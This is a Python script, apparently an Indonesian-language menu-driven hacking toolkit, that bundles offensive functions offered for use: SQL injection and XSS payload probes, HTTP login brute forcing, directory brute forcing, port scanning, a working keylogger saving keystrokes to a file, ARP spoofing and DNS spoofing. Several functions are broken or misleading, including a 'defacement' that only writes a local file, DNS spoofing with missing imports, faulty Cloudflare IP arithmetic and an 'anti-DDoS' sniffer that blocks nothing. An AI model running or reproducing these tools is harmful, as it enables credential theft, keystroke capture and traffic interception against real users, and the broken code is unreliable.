import requests
from requests.auth import HTTPBasicAuth
from urllib.parse import urljoin
import socket
import hashlib
import pynput
from pynput.keyboard import Key, Listener
import scapy.all as scapy
from scapy.layers.l2 import ARP, Ether
from scapy.sendrecv import send
from scapy.layers.inet import IP, TCP
from scapy.all import sniff, Packet
from threading import Thread

def deface_website(url, payload):
    try:
        response = requests.get(url)
        if response.status_code == 200:
            print(f"[*] Website {url} is accessible.")
            # Contoh payload HTML sederhana untuk menggantikan konten halaman
            html_payload = "<html><body><h1>Website Defaced!</h1><p>This is a defacement example.</p></body></html>"
            with open("defaced_page.html", "w") as file:
                file.write(html_payload)
            print("[*] Defaced HTML content has been saved to 'defaced_page.html'.")
        else:
            print(f"[!] Website {url} is not accessible. Status code: {response.status_code}")
    except requests.exceptions.RequestException as e:
        print(f"[!] Error accessing {url}: {e}")

def sql_injection(url, payload):
    try:
        # Contoh payload SQL Injection sederhana
        test_payload = f"' OR '1'='1"
        test_url = f"{url}?id={test_payload}"
        response = requests.get(test_url)
        if "error" in response.text.lower() or "syntax" in response.text.lower():
            print(f"[*] SQL Injection vulnerability detected. Response: {response.text}")
        else:
            print(f"[*] No SQL Injection vulnerability detected. Response: {response.text}")
    except requests.exceptions.RequestException as e:
        print(f"[!] Error testing SQL Injection: {e}")

def xss_scan(url, payload):
    try:
        # Contoh payload XSS sederhana
        test_payload = "<script>alert('XSS')</script>"
        test_url = f"{url}?search={test_payload}"
        response = requests.get(test_url)
        if test_payload in response.text:
            print(f"[*] XSS vulnerability detected. Response: {response.text}")
        else:
            print(f"[*] No XSS vulnerability detected. Response: {response.text}")
    except requests.exceptions.RequestException as e:
        print(f"[!] Error testing XSS: {e}")

def brute_force_auth(url, username_file, password_file):
    try:
        with open(username_file, 'r') as uf, open(password_file, 'r') as pf:
            usernames = uf.readlines()
            passwords = pf.readlines()

            for username in usernames:
                for password in passwords:
                    username = username.strip()
                    password = password.strip()
                    response = requests.get(url, auth=HTTPBasicAuth(username, password))
                    if response.status_code == 200:
                        print(f"[*] Successful login with {username}:{password}")
                        return
                    else:
                        print(f"[*] Failed login with {username}:{password}")

            print("[!] No valid credentials found.")
    except requests.exceptions.RequestException as e:
        print(f"[!] Error during brute force attack: {e}")

def directory_brute_forcing(url, wordlist_file):
    try:
        with open(wordlist_file, 'r') as wf:
            directories = wf.readlines()

            for directory in directories:
                directory = directory.strip()
                test_url = urljoin(url, directory)
                response = requests.get(test_url)
                if response.status_code == 200:
                    print(f"[*] Directory found: {test_url}")
                else:
                    print(f"[*] Directory not found: {test_url}")

    except requests.exceptions.RequestException as e:
        print(f"[!] Error during directory brute forcing: {e}")

def port_scanning(target_ip, ports):
    try:
        open_ports = []
        for port in ports:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(1)
                result = sock.connect_ex((target_ip, port))
                if result == 0:
                    open_ports.append(port)
                    print(f"[*] Port {port} is open.")
                else:
                    print(f"[*] Port {port} is closed.")
        if open_ports:
            print(f"[*] Open ports: {', '.join(map(str, open_ports))}")
        else:
            print("[!] No open ports found.")
    except socket.error as e:
        print(f"[!] Error during port scanning: {e}")

def banner_grabbing(target_ip, port):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.settimeout(5)
            result = sock.connect_ex((target_ip, port))
            if result == 0:
                sock.sendall(b'HEAD / HTTP/1.0\r\n\r\n')
                response = sock.recv(4096)
                print(f"[*] Banner grabbing on port {port}:\n{response.decode('utf-8')}")
            else:
                print(f"[!] Cannot connect to port {port}.")
    except socket.error as e:
        print(f"[!] Error during banner grabbing: {e}")

def key_logging():
    def on_press(key):
        try:
            with open("keylog.txt", "a") as f:
                f.write(f"{key.char}")
        except AttributeError:
            if key == Key.space:
                with open("keylog.txt", "a") as f:
                    f.write(" ")
            elif key == Key.enter:
                with open("keylog.txt", "a") as f:
                    f.write("\n")
            else:
                with open("keylog.txt", "a") as f:
                    f.write(f"[{key}]")

    with Listener(on_press=on_press) as listener:
        listener.join()

def password_hashing(password):
    hashed_password = hashlib.sha256(password.encode()).hexdigest()
    print(f"[*] Hashed password: {hashed_password}")
    return hashed_password

def arp_spoofing(target_ip, gateway_ip):
    try:
        target_mac = scapy.getmacbyip(target_ip)
        gateway_mac = scapy.getmacbyip(gateway_ip)

        packet = ARP(op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac)
        send(packet, verbose=0)

        packet = ARP(op=2, psrc=target_ip, pdst=gateway_ip, hwdst=gateway_mac)
        send(packet, verbose=0)

        print(f"[*] ARP spoofing {target_ip} and {gateway_ip}.")
    except Exception as e:
        print(f"[!] Error during ARP spoofing: {e}")

def dns_spoofing(dns_server, target_domain, spoofed_ip):
    try:
        packet = IP(dst=dns_server) / UDP(dport=53) / DNS(id=1, qd=DNSQR(qname=target_domain), aa=1, qr=1, an=DNSRR(rrname=target_domain, ttl=10, rdata=spoofed_ip))
        send(packet, verbose=0)
        print(f"[*] DNS spoofing {target_domain} to {spoofed_ip}.")
    except Exception as e:
        print(f"[!] Error during DNS spoofing: {e}")

def ddos_protection_bypass_cloudflare(target_url):
    try:
        # Mengambil IP resolver Cloudflare
        cloudflare_ips = [
            "173.245.48.0/20", "103.21.244.0/22", "103.22.200.0/22",
            "103.31.4.0/22", "141.101.64.0/18", "108.162.192.0/18",
            "190.93.240.0/20", "188.114.96.0/20", "197.234.240.0/22",
            "198.41.128.0/17", "162.158.0.0/15", "104.16.0.0/12"
        ]

        for ip_range in cloudflare_ips:
            start_ip, end_ip = ip_range.split('/')
            start_ip = int(start_ip.replace('.', ''))
            end_ip = int(end_ip)
            for ip_int in range(start_ip, start_ip + (2**(32-end_ip))):
                ip = '.'.join([str(ip_int>>(i*8)&0xFF) for i in range(4)])
                try:
                    response = requests.get(f"http://{ip}/{target_url}")
                    if response.status_code == 200:
                        print(f"[*] Bypassed Cloudflare protection using IP: {ip}")
                        return
                except requests.exceptions.RequestException as e:
                    pass

        print("[!] Could not bypass Cloudflare protection.")
    except Exception as e:
        print(f"[!] Error during Cloudflare DDoS protection bypass: {e}")

def anti_ddos(target_ip):
    def packet_callback(packet):
        if packet.haslayer(TCP):
            print(f"[*] TCP packet detected from {packet[IP].src} to {packet[IP].dst}")
            # Contoh sederhana: drop semua packet TCP ke port 80 (HTTP)
            if packet[TCP].dport == 80:
                print(f"[*] Dropping TCP packet to port 80 from {packet[IP].src}")
                return False
        return True

    print(f"[*] Starting anti-DDoS protection for IP: {target_ip}")
    sniff(filter=f"host {target_ip} and tcp", prn=packet_callback, store=0)

def start_anti_ddos():
    target_ip = input("Masukkan IP target untuk anti-DDoS protection: ")
    anti_ddos_thread = Thread(target=anti_ddos, args=(target_ip,))
    anti_ddos_thread.start()

def main():
    while True:
        print("Script Ini Di Buat Oleh Dapsz\nNote: Jangan Di Salah Gunain")
        print("\nMenu:")
        print("1. Deface Website")
        print("2. SQL Injection")
        print("3. XSS Scan")
        print("4. Brute Force Authentication")
        print("5. Directory Brute Forcing")
        print("6. Port Scanning")
        print("7. Banner Grabbing")
        print("8. Key Logging")
        print("9. Password Hashing")
        print("10. ARP Spoofing")
        print("11. DNS Spoofing")
        print("12. DDoS Protection Bypass Cloudflare")
        print("13. Anti DDoS Protection")
        print("14. Exit")
        choice = input("Pilih opsi (1/2/3/4/5/6/7/8/9/10/11/12/13/14): ")

        if choice == '1':
            website_url = input("Masukkan URL website: ")
            deface_website(website_url, "")
        elif choice == '2':
            website_url = input("Masukkan URL website: ")
            sql_injection(website_url, "")
        elif choice == '3':
            website_url = input("Masukkan URL website: ")
            xss_scan(website_url, "")
        elif choice == '4':
            website_url = input("Masukkan URL website: ")
            username_file = input("Masukkan file nama pengguna: ")
            password_file = input("Masukkan file password: ")
            brute_force_auth(website_url, username_file, password_file)
        elif choice == '5':
            website_url = input("Masukkan URL website: ")
            wordlist_file = input("Masukkan file wordlist: ")
            directory_brute_forcing(website_url, wordlist_file)
        elif choice == '6':
            target_ip = input("Masukkan IP target: ")
            ports = list(map(int, input("Masukkan daftar port (pisahkan dengan koma): ").split(',')))
            port_scanning(target_ip, ports)
        elif choice == '7':
            target_ip = input("Masukkan IP target: ")
            port = int(input("Masukkan port: "))
            banner_grabbing(target_ip, port)
        elif choice == '8':
            print("[*] Starting key logging. Press Ctrl+C to stop.")
            key_logging()
        elif choice == '9':
            password = input("Masukkan password: ")
            password_hashing(password)
        elif choice == '10':
            target_ip = input("Masukkan IP target: ")
            gateway_ip = input("Masukkan IP gateway: ")
            arp_spoofing(target_ip, gateway_ip)
        elif choice == '11':
            dns_server = input("Masukkan IP DNS server: ")
            target_domain = input("Masukkan domain target: ")
            spoofed_ip = input("Masukkan IP spoofed: ")
            dns_spoofing(dns_server, target_domain, spoofed_ip)
        elif choice == '12':
            target_url = input("Masukkan URL target: ")
            ddos_protection_bypass_cloudflare(target_url)
        elif choice == '13':
            start_anti_ddos()
        elif choice == '14':
            print("Exiting the program.")
            break
        else:
            print("Opsi tidak valid. Silakan coba lagi.")

if __name__ == "__main__":
    main()
